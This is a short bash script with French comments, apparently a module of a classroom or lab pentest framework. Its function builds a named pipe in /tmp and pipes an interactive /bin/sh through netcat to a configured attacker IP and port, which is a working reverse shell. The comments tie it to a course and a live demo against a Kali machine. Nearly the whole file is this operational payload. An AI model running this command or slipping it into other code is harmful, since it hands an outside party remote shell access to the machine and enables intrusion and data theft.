#!/bin/bash
# Module Offensive : Reverse Shell via Named Pipe
# Basé sur la technique du cours "Netcat, Pipes Nommées" (Page 42)

# CONFIGURATION
ATTACKER_IP="192.168.62.132"  # <--- METTRE L'IP DE VOTRE KALI ICI !!!
ATTACKER_PORT="4444"

main_offensive() {
    echo -e "\n\033[0;36m[OFFENSIVE] Lancement du Reverse Shell (Named Pipe)...\033[0m"
    
    echo -e "\033[1;33m[ATTENTION] Le script va se figer ici tant que le shell est actif."
    echo -e "Une fois connecté sur Kali, tapez 'exit' pour continuer le framework.\033[0m"

    # Technique du PDF Page 42 : Named Pipe (mkfifo)
    # Cela contourne l'absence de l'option -e sur les vieux netcat
    rm -f /tmp/f
    mkfifo /tmp/f
    
    # On lance la connexion
    # Le '&' à la fin n'est PAS mis pour que vous puissiez faire la démo en direct
    cat /tmp/f | /bin/sh -i 2>&1 | nc $ATTACKER_IP $ATTACKER_PORT > /tmp/f
    
    # Nettoyage après fermeture
    rm -f /tmp/f
    
    echo -e "\n\033[0;32m[TERMINE] Shell fermé. Retour au framework.\033[0m"
}

export -f main_offensive
